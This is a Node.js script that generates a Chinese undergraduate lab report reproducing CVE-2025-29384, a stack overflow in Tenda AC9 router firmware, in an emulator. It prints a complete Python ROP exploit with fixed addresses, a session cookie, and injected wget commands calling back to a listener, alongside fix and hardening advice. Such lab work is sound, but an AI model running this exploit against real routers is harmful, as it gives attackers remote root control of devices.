// 生成 CVE-2025-29384 课程报告 v2：完全对齐模板格式 + 真实截图
const fs = require('fs');
const path = require('path');
const {
  Document, Packer, Paragraph, TextRun, Table, TableRow, TableCell, ImageRun,
  AlignmentType, HeadingLevel, BorderStyle, WidthType, ShadingType,
  VerticalAlign, PageNumber, PageBreak, Footer,
} = require('docx');

const FIGS = path.join(__dirname, 'figs');
const OUT = path.join(__dirname, '..', '项目报告-CVE-2025-29384漏洞分析与复现.docx');

// 模板字体规格
const F_BODY = { ascii: 'Times New Roman', hAnsi: 'Times New Roman', eastAsia: '宋体' };
const F_HEI = { ascii: 'Times New Roman', hAnsi: 'Times New Roman', eastAsia: '黑体' };
const F_CODE = { ascii: 'Consolas', hAnsi: 'Consolas', eastAsia: '宋体' };
const F_EQ = { ascii: 'Calibri', hAnsi: 'Calibri', eastAsia: '等线' }; // 封面项目名称值

// 正文段（宋体/Times 12pt, 单倍行距, 默认两端对齐）
const para = (text, o = {}) => new Paragraph({
  alignment: AlignmentType.JUSTIFIED, spacing: { after: 0, ...(o.para || {}) },
  ...(o.p || {}),
  children: [new TextRun({ text, size: 24, ...(o.run || {}), font: F_BODY })],
});
const paraRuns = (runs, o = {}) => new Paragraph({
  alignment: AlignmentType.JUSTIFIED, spacing: { after: 0, ...(o.para || {}) },
  ...(o.p || {}),
  children: runs.map(r => new TextRun({ size: 24, ...r, font: r.font || F_BODY })),
});
// 章标题: 黑体15pt 自动编号 一、 (level0) / 1.1 (level1)
const h1 = t => new Paragraph({
  heading: HeadingLevel.HEADING_2, numbering: { reference: 'chap', level: 0 },
  spacing: { before: 100, after: 100, line: 240 },
  children: [new TextRun({ text: t, size: 30, font: F_HEI })],
});
const h2 = t => new Paragraph({
  heading: HeadingLevel.HEADING_3, numbering: { reference: 'chap', level: 1 },
  spacing: { before: 80, after: 80, line: 240 },
  children: [new TextRun({ text: t, size: 28, font: F_HEI })],
});
const bullet = t => new Paragraph({
  numbering: { reference: 'dot', level: 0 }, spacing: { after: 0, line: 240 },
  children: [new TextRun({ text: t, size: 24, font: F_BODY })],
});
const codeBlock = (title, lines) => {
  const out = [];
  if (title) out.push(new Paragraph({
    spacing: { before: 80, after: 40, line: 240 },
    children: [new TextRun({ text: title, bold: true, size: 21, color: '444444', font: F_BODY })],
  }));
  lines.forEach(ln => out.push(new Paragraph({
    shading: { type: ShadingType.CLEAR, fill: 'F4F4F1' },
    spacing: { after: 0, line: 240 }, indent: { left: 200, right: 200 },
    children: [new TextRun({ text: ln.length ? ln : ' ', size: 18, font: F_CODE, color: '222222' })],
  })));
  out.push(new Paragraph({ spacing: { after: 80 }, children: [] }));
  return out;
};
const figure = (file, w0, h0, cap, W = 540) => {
  const H = Math.round(h0 * W / w0);
  return [
    new Paragraph({
      alignment: AlignmentType.CENTER, spacing: { before: 80, after: 20, line: 240 },
      children: [new ImageRun({ data: fs.readFileSync(path.join(FIGS, file)), transformation: { width: W, height: H } })],
    }),
    new Paragraph({
      alignment: AlignmentType.CENTER, spacing: { after: 80, line: 240 },
      children: [new TextRun({ text: cap, bold: true, size: 21, color: '444444', font: F_BODY })],
    }),
  ];
};
const bd = { style: BorderStyle.SINGLE, size: 4, color: '808080' };
const infoTable = rows => new Table({
  width: { size: 100, type: WidthType.PERCENTAGE },
  borders: { top: bd, bottom: bd, left: bd, right: bd, insideHorizontal: bd, insideVertical: bd },
  rows: rows.map(([k, v]) => new TableRow({
    children: [
      new TableCell({
        width: { size: 22, type: WidthType.PERCENTAGE }, verticalAlign: VerticalAlign.CENTER,
        shading: { type: ShadingType.CLEAR, fill: 'F2F2F0' },
        children: [new Paragraph({ spacing: { before: 40, after: 40, line: 240 }, children: [new TextRun({ text: k, bold: true, size: 21, font: F_BODY })] })],
      }),
      new TableCell({
        width: { size: 78, type: WidthType.PERCENTAGE }, verticalAlign: VerticalAlign.CENTER,
        children: [new Paragraph({ spacing: { before: 40, after: 40, line: 240 }, children: [new TextRun({ text: v, size: 21, font: F_BODY })] })],
      }),
    ],
  })),
});
const blank = (n = 1, center = false) => Array.from({ length: n }, () => new Paragraph({
  alignment: center ? AlignmentType.CENTER : undefined, children: [],
}));
const pb = () => new Paragraph({ children: [new PageBreak()] });

// ---------- 封面（对齐模板：6空段+黑体36pt标题+空段+表格） ----------
const coverCell = (t, fnt) => new Paragraph({
  spacing: { before: 60, after: 60, line: 240 },
  children: [new TextRun({ text: t, size: fnt.size, font: fnt.font })],
});
const cover = [
  ...blank(6),
  new Paragraph({
    alignment: AlignmentType.CENTER, spacing: { after: 0, line: 240 },
    children: [new TextRun({ text: '本科课程项目报告', bold: true, size: 72, font: F_HEI })],
  }),
  ...blank(1, true),
  ...blank(4),
  new Table({
    alignment: AlignmentType.CENTER, width: { size: 88, type: WidthType.PERCENTAGE },
    borders: {
      top: { style: BorderStyle.NONE }, bottom: { style: BorderStyle.NONE },
      left: { style: BorderStyle.NONE }, right: { style: BorderStyle.NONE },
      insideHorizontal: { style: BorderStyle.NONE }, insideVertical: { style: BorderStyle.NONE },
    },
    rows: [
      new TableRow({
        children: [
          new TableCell({
            width: { size: 26, type: WidthType.PERCENTAGE },
            children: [coverCell('项目名称：', { size: 44, font: F_HEI })],
          }),
          new TableCell({
            width: { size: 74, type: WidthType.PERCENTAGE },
            children: [coverCell('CVE-2025-29384 Tenda AC9 栈溢出漏洞分析与复现', { size: 32, font: F_EQ })],
          }),
        ],
      }),
    ],
  }),
  ...blank(1),
  new Table({
    alignment: AlignmentType.CENTER, width: { size: 88, type: WidthType.PERCENTAGE },
    borders: {
      top: { style: BorderStyle.NONE }, bottom: { style: BorderStyle.NONE },
      left: { style: BorderStyle.NONE }, right: { style: BorderStyle.NONE },
      insideHorizontal: { style: BorderStyle.NONE }, insideVertical: { style: BorderStyle.NONE },
    },
    rows: [
      ['姓    名：', '　　　　　　', '学    号：', '　　　　　　　　'],
      ['年    级：', '　　　　　　', '指导老师：', '许方亮 讲师'],
      ['实 验 室：', '307-211', '实验日期：', '2026 年 12 月 9 日'],
    ].map(r => new TableRow({
      children: r.map((c, i) => new TableCell({
        width: { size: i % 2 === 0 ? 22 : 28, type: WidthType.PERCENTAGE },
        children: [coverCell(c, { size: 28, font: F_HEI })],
      })),
    })),
  }),
  pb(),
];

// ---------- 一、目的与要求 ----------
const ch1 = [
  h1('目的与要求'),
  h2('项目目的'),
  para('本项目以 2025 年公开的 Tenda AC9 路由器栈溢出漏洞 CVE-2025-29384 为对象，通过固件仿真、静态分析、动态调试与漏洞利用的全流程实践，达到以下目的：'),
  bullet('理解栈缓冲区溢出漏洞的成因、危害与利用条件，掌握 ARM 32 位架构下函数调用约定与栈帧布局；'),
  bullet('掌握基于 FirmAE + QEMU 的固件仿真环境搭建方法，能够运行目标固件的 Web 服务并进行网络交互；'),
  bullet('掌握静态分析（Ghidra 反编译）与动态调试（gdb-multiarch）相结合的漏洞定位方法；'),
  bullet('理解 ROP（Return-Oriented Programming）利用原理，掌握在 ASLR 关闭环境下构造利用链的方法；'),
  bullet('掌握漏洞验证性利用（PoC/RCE）的编写与取证方法，理解对应的修补方案与防护措施。'),
  h2('项目要求'),
  bullet('在仿真环境中完整复现 CVE-2025-29384，实现从远程 HTTP 请求到目标设备 root 权限任意命令执行的验证闭环；'),
  bullet('记录分析复现全过程，包括漏洞基本情况、成因分析（结合代码与图示）、利用原理、利用代码、利用过程演示（截图与说明）、修补方法与防护措施；'),
  bullet('整理复现过程中遇到的问题与相关知识点，形成实验笔记与总结。'),
  pb(),
];

// ---------- 二、原理与方法 ----------
const ch2 = [
  h1('原理与方法'),
  h2('漏洞基本情况'),
  para('CVE-2025-29384 是腾达（Tenda）AC9 路由器固件中的一个栈缓冲区溢出漏洞，基本情况如下表所示：'),
  infoTable([
    ['漏洞编号', 'CVE-2025-29384'],
    ['漏洞类型', '栈缓冲区溢出（CWE-121），可导致任意代码执行'],
    ['影响组件', 'Tenda AC9 固件 httpd 主控程序的 GoForm 表单处理链路，接口 /goform/AdvSetMacMtuWan 的 mac 参数'],
    ['影响范围', 'Tenda AC9 V15.03.05.14（公开披露版本）；使用相同 GoForm 处理逻辑的相邻固件版本可能同样受影响'],
    ['漏洞后果', '远程攻击者可覆盖 httpd 进程（以 root 运行）的函数返回地址，劫持控制流执行任意命令，完全控制路由器（篡改 DNS/防火墙规则、嗅探流量、作为跳板渗透内网等）'],
    ['利用条件', '(1) 攻击者可达设备 Web 管理端口（80）；(2) 持有有效登录会话 cookie——该固件会话 cookie 由密码哈希生成，空密码设备可直接计算；(3) mac 参数需先通过与 wan1.macaddr 的一致性检查，可先提交一次正常 MAC 再溢出'],
    ['CVSS 评分', '高危（公开评级 8.8/10，AV:N/AC:L/PR:L/UI:N）'],
  ]),
  para('该漏洞是路由器固件中最典型的“表单参数未校验长度直接拷贝到栈上”问题，且位于以 root 权限运行、默认暴露在 LAN 侧的服务进程中，利用门槛低、危害大。'),
  h2('漏洞成因分析'),
  para('AC9 的 Web 服务由 httpd 提供，采用 GoForm 框架分发表单请求。当浏览器 POST /goform/AdvSetMacMtuWan 时，httpd 在同一调用链内完成参数读取、校验与落盘，关键逻辑如下：'),
  ...codeBlock('代码清单 1  漏洞函数关键逻辑（Ghidra 反编译整理，ARM 32 位）', [
    'int formAdvSetMacMtuWan(webContext *wp) {',
    '    char mac_buf[...];              // 栈上固定大小缓冲区',
    '    char *v;',
    '    v = websGetVar(wp, "mac", "");  // ① 直接取用户输入, 长度不限',
    '    // ② 与 NVRAM 中 wan1.macaddr 做一致性检查(仅比较内容)',
    '    if (check_valid_mac(v) != 0) {',
    '        memcpy(mac_buf, nvram_get("wan1.macaddr"), 0x11);',
    '    } else {',
    '        strcpy(mac_buf, v);         // ③ 漏洞根因: 无边界检查',
    '    }',
    '    ...',
    '}   // ④ 函数尾声 POP {R4,R5,R11,PC} 时返回地址已被覆盖',
  ]),
  paraRuns([
    { text: '问题出在第 ③ 步的 ' },
    { text: 'strcpy(mac_buf, v)', font: F_CODE, size: 22 },
    { text: '：strcpy 不检查目标缓冲区边界，遇到 \\0 才停止。攻击者通过 mac 参数提交远超缓冲区大小的字符串时，超出部分沿栈连续向下覆盖，最终覆盖保存的寄存器现场（R4、R5、FP）与返回地址 PC。第 ② 步的一致性检查只校验内容，攻击者让 mac 的前 16 字节等于原 MAC 值即可通过，而溢出发生在检查之后的拷贝环节，无法阻止。' },
  ]),
  para('图 2 给出了从攻击请求到控制流劫持的完整成因调用链，右侧标注了关键代码与实测栈槽位。'),
  ...figure('fig_cause_chain.png', 1500, 900, '图 2  CVE-2025-29384 漏洞成因调用链'),
  h2('漏洞利用原理'),
  para('利用核心思路：返回地址 PC 完全可控，令其指向二进制中现成的指令片段（gadget），配合栈上布置的参数串成 ROP 链，最终调用 libc 的 system() 执行任意命令。目标平台为 qemu-system-arm -M virt 仿真环境，ASLR 关闭，栈地址与 libc 基址固定：payload 在栈上起始地址 S = 0xBEFFF9E4，libc 基址 = 0xB6D90000（均经 gdb 实测）。'),
  paraRuns([
    { text: '通过 gdb 断点观察处理函数尾声（httpd 0xa60b4 附近的 ' },
    { text: 'SUB SP, R11, #12; POP {R4, R5, R11, PC}', font: F_CODE, size: 22 },
    { text: '），确认寄存器取数槽位：R4 ← S+212，R5 ← S+216，FP ← S+220，PC ← S+224，POP 后 SP = S+228。payload 布局如图 3：前 16 字节为原 MAC 值（通过一致性检查），其后 0x41 填充至 S+220，S+224 起依次布置 gadget 地址、命令字符串地址与 system 地址，S+236 起为命令字符串。' },
  ]),
  ...figure('fig_stack_layout.png', 1520, 830, '图 3  溢出后栈布局与 ROP 数据槽位（地址均经 gdb 实测）'),
  para('ROP 链执行流程如图 4：函数返回时 PC 被劫持到 libc 的 pop {r0, pc} gadget，将栈上 S+228 的命令字符串地址弹入 R0（system 的第一个参数），再将 S+232 的 system 地址弹入 PC，完成 system(cmd) 调用，以 root 权限执行任意命令。'),
  ...figure('fig_rop_flow.png', 1500, 760, '图 4  ROP 链执行流程与关键约束'),
  paraRuns([
    { text: '两个关键工程细节：' },
    { text: '(1) payload 全程不能含 0x00 字节', bold: true },
    { text: '——strcpy 以 NUL 截断，所有地址与填充值都必须无零字节（gadget 0xB6DEAE7C 恰好满足），结尾 NUL 由 strcpy 自动补齐；' },
    { text: '(2) 命令字符串必须放在 system 栈帧上方', bold: true },
    { text: '——调试中发现命令放 S+32 等较低地址时，system() 内部 posix_spawn 子进程在共享栈上构建 argv 会将其踩踏改写导致失败，故最终固定在 S+236。' },
  ]),
  pb(),
];

// ---------- 三、工具与环境 ----------
const ch3 = [
  h1('工具与环境'),
  h2('相关工具'),
  infoTable([
    ['固件仿真框架', 'FirmAE（binwalk 解包 + qemu-system-arm 全系统仿真）'],
    ['目标固件', 'Tenda AC9 V15.03.05.14 官方固件（US_AC9V1.0br_V15.03.05.14_multi_TD01.bin）'],
    ['仿真目标', 'qemu-system-arm -M virt，内核 4.1.17，ARM 32 位'],
    ['静态分析工具', 'Ghidra（ARM/Thumb 反编译）、binwalk、strings'],
    ['动态调试工具', 'gdb-multiarch（连接 qemu gdbstub :1234）'],
    ['利用脚本', 'Python3 + requests（exploit.py）'],
    ['辅助取证', 'python3 -m http.server（HTTP 监听器）、串口日志（firmadyne 内核钩子输出）'],
    ['终端环境', 'WSL2 (Ubuntu) + Windows Terminal + tmux（本文所有终端截图均为真实操作画面）'],
  ]),
  h2('软件环境'),
  para('仿真环境的整体架构如图 1：宿主机通过 FirmAE 启动目标固件，QEMU 用户态网络将宿主机 8080 端口转发到固件 80 端口；固件内进程处于 10.0.2.0/24 网段（网关 10.0.2.2 即宿主机）。利用成功后，注入的 wget 命令从固件内反向请求宿主机 9999 端口的监听器，构成 RCE 的带外取证通道。串口日志由 firmadyne 内核钩子输出，用于观察 httpd 行为并验证命令落盘。'),
  ...figure('fig_env_arch.png', 1600, 880, '图 1  仿真环境架构与利用/取证通道'),
  para('环境要点：'),
  bullet('QEMU 用户态网络中固件 IP 为 10.0.2.15，宿主机为 10.0.2.2；宿主机访问 127.0.0.1:8080 即可达固件 Web 管理界面；'),
  bullet('固件启动后 httpd 以 root 运行并绑定 80 端口，LAN 内任意主机可达；'),
  bullet('仿真内核 ASLR 默认关闭，栈与 libc 地址固定，与真实设备条件一致。'),
  pb(),
];

// ---------- 四、过程与分析 ----------
const ch4 = [
  h1('项目过程与分析'),
  h2('环境搭建与服务确认'),
  para('使用 FirmAE 对官方固件包执行解包、根文件系统提取与仿真配置。固件启动后通过串口日志确认 httpd 以 root 身份绑定 80 端口；宿主机侧先用 curl 探活目标（127.0.0.1:8080 → 固件 80），确认 Web 服务可达，如图 5 所示（以下终端截图均为实验环境中的真实操作画面）。'),
  ...figure('real/shot1_probe.png', 981, 997, '图 5  curl 探活目标：HTTP 302 重定向，Web 服务可达'),
  para('补充说明：AC9 管理界面基于 Microsoft Silverlight 渲染，现代浏览器已无法加载该插件（登录页仅显示 “Get Microsoft Silverlight” 占位），因此利用过程通过 HTTP 接口直接交互演示，不影响漏洞本身的复现。'),
  h2('静态分析定位漏洞'),
  para('将 httpd 二进制载入 Ghidra，通过字符串 AdvSetMacMtuWan、websGetVar 交叉引用定位到表单处理函数，整理出 2.2 节代码清单 1 所示的关键逻辑，确认 mac 参数经 strcpy 无边界拷贝到栈缓冲区；同时在函数尾声发现 SUB SP, R11, #12; POP {R4, R5, R11, PC}，说明返回地址位于栈上固定偏移，具备稳定的劫持点。'),
  h2('动态调试确认栈布局'),
  para('利用 qemu 的 gdbstub（:1234），宿主机 gdb-multiarch attach 全系统，在 system 入口（libc 0xb6dea270）设置条件断点 $r0 == 0xbefffad0（注入命令的固定地址）。发送恶意 mac 后断点命中，如图 6 所示：pc=0xb6dea270（system 入口）、r0=0xbefffad0 指向注入的命令字符串 “wget http://10.0.2.2:9999/resp-test”、r4=r5=0x41414141（溢出填充标志）、sp=0xbefffad0；x/12wx 0xbefff9e4 显示 payload 起始处为 MAC 种子 “1122334455667788”（0x32323131…小端）与 0x41 填充，与栈布局分析逐项吻合。'),
  ...figure('real/shot8_gdb.png', 981, 997, '图 6  gdb 动态调试：条件断点命中 libc system 入口，寄存器与栈内容与 payload 布局吻合'),
  h2('利用代码（exploit.py）'),
  para('根据实测布局编写利用脚本，完整代码如下：'),
  ...codeBlock('代码清单 2  exploit.py（Python3，完整利用脚本）', [
    'import struct, sys, urllib.parse',
    'import requests',
    '',
    'PAYLOAD_ADDR   = 0xBEFFF9E4   # mac 值栈上起始地址 (strcpy 目标, gdb 实测)',
    'CMD_OFFSET     = 236          # 命令字符串偏移 (system 栈帧上方安全区)',
    'CMD_ADDR       = PAYLOAD_ADDR + CMD_OFFSET',
    'FAKE_FP        = 0xBEFFFE10   # FP 槽位填充 (仅需无 0x00 字节)',
    'ADDR_POP_R0_PC = 0xB6DEAE7C   # libc+0x5ae7c: pop {r0, pc} (无 0x00 字节)',
    'ADDR_SYSTEM    = 0xB6DEA270   # libc system()',
    'SEED_MAC       = b"1122334455667788"   # 与 wan1.macaddr 预置一致',
    'COOKIE         = "password=452b97084f53fd461f33687a27a21f4dpxatgb"',
    '',
    'def p32(x):',
    '    return struct.pack("<I", x)',
    '',
    'def build_payload(cmd):',
    '    region = SEED_MAC + b"BBBB" + b"A" * (220 - 20)',
    '    tail   = p32(FAKE_FP) + p32(ADDR_POP_R0_PC) \\',
    '           + p32(CMD_ADDR) + p32(ADDR_SYSTEM)',
    '    return region + tail + cmd + b"\\x00"',
    '',
    'def main():',
    '    s = requests.Session()',
    '    s.cookies.set("password", COOKIE.split("=", 1)[1])',
    '    payload = build_payload(sys.argv[2].encode())',
    '    # 手动 %XX 编码后按 latin1 发送, 避免 requests 重编码破坏二进制',
    '    body = ("wanMTU=1480&wanSpeed=auto&cloneType=2&mac="',
    '            + urllib.parse.quote(payload, safe="")).encode("latin1")',
    '    r = s.post(sys.argv[1] + "/goform/AdvSetMacMtuWan",',
    '               data=body, timeout=10)',
    '    if "1094795585" in r.text:   # errCode == 0x41414141',
    '        print("[+] ROP 已触发 system()")',
    '',
    'main()',
  ]),
  para('脚本要点：'),
  bullet('build_payload 按图 3 布局构造 payload：16 字节种子 MAC + 0x41 填充 + FP 占位 + gadget/参数/system 地址 + 命令字符串，总长 276 字节，全程不含 0x00；'),
  bullet('mac 参数值经 %XX 全量 URL 编码后以 latin1 发送，保证二进制地址字节原样到达 strcpy；'),
  bullet('通过 errCode=0x41414141 特征即时判定溢出命中；命令选用 wget 反向请求宿主机监听器，形成带外取证。'),
  h2('漏洞利用过程演示'),
  para('利用全过程如下：热身通过一致性检查 → 发送恶意 mac 验证劫持标志 → exploit.py 触发 ROP → 监听器取证 → 目标机内验证命令落盘。'),
  para('第一步，热身：提交与 wan1.macaddr 一致的正常 MAC（1122334455667788），使后续 payload 前 16 字节能通过一致性检查，响应 errCode=0 表示表单处理正常，如图 7 所示。'),
  ...figure('real/shot2_warmup.png', 981, 997, '图 7  热身：提交正常 MAC，通过配置一致性检查'),
  para('第二步，直接向 mac 参数发送 276 字节恶意 payload，目标返回 {"errCode":1094795585}，即 0x41414141——该值正是 payload 中填充 R4/R5 槽位的数据，说明函数尾声 POP 已取到攻击者布置的数据、控制流劫持成功，如图 8 所示。'),
  ...figure('real/shot7_errcode.png', 981, 997, '图 8  发送恶意 mac：响应 errCode=0x41414141 表明 PC 劫持成功'),
  para('第三步，运行完整利用脚本 exploit.py，注入命令 wget http://10.0.2.2:9999/RCE-CONFIRMED。脚本发出后连接被目标重置——ROP 链接管控制流后 httpd 进程状态异常属预期现象，命令已注入执行，如图 9 所示。'),
  ...figure('real/shot3_exploit.png', 981, 997, '图 9  运行 exploit.py：276 字节 payload 注入，ROP 触发后连接重置'),
  para('第四步，检查宿主机 9999 端口监听器日志：监听器收到来自固件内 wget（root 身份）的 GET /RCE-CONFIRMED 请求——注入的命令已在目标机上执行，且目标可主动反连攻击者，RCE 成立，如图 10 所示。'),
  ...figure('real/shot4_listener.png', 981, 997, '图 10  监听器日志记录到目标反连：GET /RCE-CONFIRMED'),
  para('第五步，观察串口日志中的内核现场：httpd 收到攻击后触发 fatal signal 11（SIGSEGV），PC 位于 0x1088c——ROP 链无干净退出路径，执行 system 后进程崩溃属预期，如图 11 所示。'),
  ...figure('real/shot5_serial_crash.png', 981, 997, '图 11  串口日志：httpd 触发 SIGSEGV，PC 位于 0x1088c'),
  para('第六步，在固件串口控制台内验证命令副作用：/tmp 目录下存在 exploit 注入的 wget 落盘文件 PWNED_RCE_CVE-2025-29384，属主为 root，证明任意命令以 root 权限执行，如图 12 所示。'),
  ...figure('real/shot6_serial_pwned.png', 981, 997, '图 12  目标机内验证：注入命令以 root 落盘'),
  para('至此形成完整证据闭环：① errCode=0x41414141（劫持发生）→ ② 监听器收到反连（命令执行）→ ③ 目标文件系统出现 root 属主文件（命令落盘）→ ④ gdb 断点在 system 入口抓到注入命令（利用链逐帧还原）。漏洞复现成功。'),
  h2('漏洞修补方法与防护措施'),
  para('修补层面（固件开发者视角）：'),
  bullet('根因修复：对 websGetVar 取回的 mac 参数执行严格长度与字符白名单校验（长度 ≤ 17，仅允许十六进制字符与冒号），校验失败直接返回错误页；'),
  bullet('替换危险函数：将 strcpy(mac_buf, v) 改为 snprintf(mac_buf, sizeof(mac_buf), "%s", v) 或 strlcpy，杜绝无边界拷贝；'),
  bullet('同源排查：以相同模式审计固件内其余 form* 处理函数中的 strcpy 调用点，统一按上述方式修复；'),
  bullet('加固编译：启用 -fstack-protector-strong（栈保护 Canary）、_FORTIFY_SOURCE=2（strcpy/snprintf 运行时检查），并开启 NX/ASLR 支持。'),
  para('防护层面（设备使用者与网络管理者视角）：'),
  bullet('及时升级厂商发布的修复版本固件；补丁可用前将路由器管理界面限制为内网可信主机可达，关闭 WAN 侧管理；'),
  bullet('杜绝默认/空密码：空密码设备的会话 cookie 可被直接计算，等于向攻击者开放了利用前置条件；'),
  bullet('在网络边界检测特征请求：POST /goform/AdvSetMacMtuWan 且 mac 参数超长（> 20 字符）即可判定为利用尝试；'),
  bullet('监控异常外联：本利用的反连通道也提示运维侧应对 IoT 设备的异常出站请求保持告警。'),
  pb(),
];

// ---------- 五、问题与知识点 ----------
const ch5 = [
  h1('问题与知识点笔记'),
  h2('复现过程中遇到的问题'),
  paraRuns([
    { text: '问题 1：利用初期命令“执行了但没效果”。', bold: true },
    { text: '最初把命令字符串放在 payload 前部（S+32 附近），gdb 断点显示 system() 已被调用但 wget 未发出。在 system 内部观察内存发现命令字符串已被改写——system() 内部 posix_spawn 子进程（CLONE_VFORK）与父进程共享栈，构建 argv 时把低地址处的命令踩踏掉了。解决：把命令字符串移到 S+236（高于 system 栈帧活动区）后稳定成功。' },
  ]),
  paraRuns([
    { text: '问题 2：payload 中出现 0x00 导致溢出“无声失败”。', bold: true },
    { text: '部分 libc gadget 地址含零字节，strcpy 提前截断，请求看似正常但未溢出。解决：筛选 gadget 与所有槽位值时增加“无 0x00 字节”约束，FP 槽位用 0xBEFFFE10 占位即可。' },
  ]),
  paraRuns([
    { text: '问题 3：requests 库破坏二进制 payload。', bold: true },
    { text: 'payload 先 %XX 编码为纯 ASCII 后本无此问题，但若直接以 bytes 传 data，requests 会按 UTF-8 重编码 latin1 字符串导致字节变形。解决：手动 urllib.parse.quote 全量编码后按 latin1 编码发送。' },
  ]),
  paraRuns([
    { text: '问题 4：gdb 中误用 kill 导致仿真虚拟机冻结。', bold: true },
    { text: '在 gdb 会话中执行 kill 会连带杀死 init 进程，虚拟机整体失去响应，只能重启仿真环境。此后调试统一只 detach + quit；gdb 超时被外部杀掉同样会冻结 VM。' },
  ]),
  paraRuns([
    { text: '问题 5：宿主机与固件间网络时通时断。', bold: true },
    { text: 'QEMU 用户态网络的 ARP 映射会在宿主机侧老化，导致利用请求偶发无法到达。解决：利用固件内自带 wget 反向请求宿主机监听器刷新 ARP 后再发利用；监听器需用 setsid 脱离终端运行，否则随 shell 退出被杀。' },
  ]),
  paraRuns([
    { text: '问题 6：gdb 断点验证时条件地址写错导致长时间不命中。', bold: true },
    { text: '在 system 入口设断点验证注入命令时，误将命令地址写成 0xBEFFFAE4（心算偏移出错），实际 CMD_ADDR = 0xBEFFF9E4 + 236 = 0xBEFFFAD0。同时 httpd 自身也会调用 system（如 echo 270 > /etc/httpd.pid），无条件断点会被合法调用抢先命中。解决：用 x/s $r0 校验命中参数 + 修正条件 $r0 == 0xbefffad0 后精准命中（即图 6）。' },
  ]),
  h2('知识点总结'),
  bullet('ARM 32 位调用约定与栈帧：参数经 R0–R3 传递，函数尾声 POP {R4, R5, R11, PC} 一次性恢复现场并返回，返回地址位于栈上固定偏移——这是栈溢出劫持的落点；'),
  bullet('ROP 原理：不注入代码，只复用二进制内现成指令片段（gadget），以“弹栈赋值 + 跳转”串链完成任意调用，可绕过 NX；'),
  bullet('ASLR 与利用的关系：ASLR 关闭时栈/libc 地址固定，利用可一次命中；开启后需信息泄露或暴力尝试，防御价值显著；'),
  bullet('strcpy 类无边界函数的危害模式与 snprintf/strlcpy 的安全替代；'),
  bullet('固件仿真方法论：FirmAE/binwalk 解包 → qemu 全系统仿真 → 端口转发 → gdbserver/gdbstub 动态调试 → 串口取证，同样适用于其他 IoT 漏洞研究；'),
  bullet('漏洞验证的取证意识：劫持标志（errCode 回显）、带外反连、落盘文件、断点现场四类证据相互独立、互相印证，构成完整证据链。'),
  pb(),
];

// ---------- 六、总结 ----------
const ch6 = [
  h1('总结'),
  para('本项目完整复现了 Tenda AC9 固件 CVE-2025-29384 栈溢出漏洞：在 FirmAE + QEMU 仿真环境中运行真实固件，通过 Ghidra 静态分析定位 /goform/AdvSetMacMtuWan 接口中 mac 参数的无边界 strcpy，通过 gdb 动态调试实测栈槽位与 libc 基址，构造 276 字节的无零字节 payload 与三级 ROP 链（POP 覆盖返回地址 → pop {r0, pc} 设置参数 → system 执行命令），最终实现远程 root 权限任意命令执行，并以 errCode=0x41414141、监听器反连 GET /RCE-CONFIRMED、目标 /tmp 落盘 root 文件、gdb 断点命中 system 入口四项独立证据形成验证闭环。'),
  para('通过本项目的实践，对“输入未校验 → 栈溢出 → 控制流劫持 → ROP 利用 → 修复加固”这一漏洞全生命周期有了系统认识。深刻的体会有两点：一是利用的稳定性取决于对运行时细节的把握——system() 内部子进程对共享栈的踩踏、payload 零字节约束等“工程细节”往往比“找到溢出点”更耗时，动态调试是解决这类问题的唯一手段；二是漏洞的危害评估必须结合真实运行环境——httpd 以 root 运行、空密码会话可计算、固件无 ASLR/NX 防护，多个条件叠加才使该漏洞成为可直接远程利用的高危问题。'),
  para('从防护角度看，该漏洞的根因修复极其简单（一处长度校验 + 一处安全拷贝函数替换），但厂商修复滞后与存量设备无法自动升级才是 IoT 安全的真正难题。对开发者，应在固件开发期启用编译期加固并对所有表单输入执行白名单校验；对使用者与运维者，应缩小管理界面的暴露面、杜绝默认口令并监控异常外联。安全从来不是单点问题，而是开发、加固、运营三端共同的责任。'),
];

// ---------- 组装 ----------
const doc = new Document({
  styles: {
    default: {
      document: {
        run: { font: F_BODY, size: 24 },
        paragraph: { spacing: { line: 240 } },
      },
    },
  },
  numbering: {
    config: [
      {
        reference: 'chap',
        levels: [
          { level: 0, format: 'chineseCountingThousand', text: '%1、', alignment: AlignmentType.LEFT,
            style: { paragraph: { indent: { left: 0, hanging: 0 } } } },
          { level: 1, format: 'decimal', text: '%1.%2', alignment: AlignmentType.LEFT,
            style: { paragraph: { indent: { left: 0, hanging: 0 } } } },
        ],
      },
      {
        reference: 'dot',
        levels: [{ level: 0, format: 'bullet', text: '•', alignment: AlignmentType.LEFT,
          style: { paragraph: { indent: { left: 420, hanging: 210 } } } }],
      },
    ],
  },
  sections: [{
    properties: {
      page: {
        size: { width: 11906, height: 16838 },   // A4
        margin: { top: 1701, right: 1701, bottom: 1701, left: 1701 },  // 3cm
      },
    },
    footers: {
      default: new Footer({
        children: [new Paragraph({
          alignment: AlignmentType.CENTER,
          children: [new TextRun({ children: [PageNumber.CURRENT], size: 18, font: F_BODY })],
        })],
      }),
    },
    children: [...cover, ...ch1, ...ch2, ...ch3, ...ch4, ...ch5, ...ch6],
  }],
});

Packer.toBuffer(doc).then(buf => {
  fs.writeFileSync(OUT, buf);
  console.log('written:', OUT, buf.length, 'bytes');
});
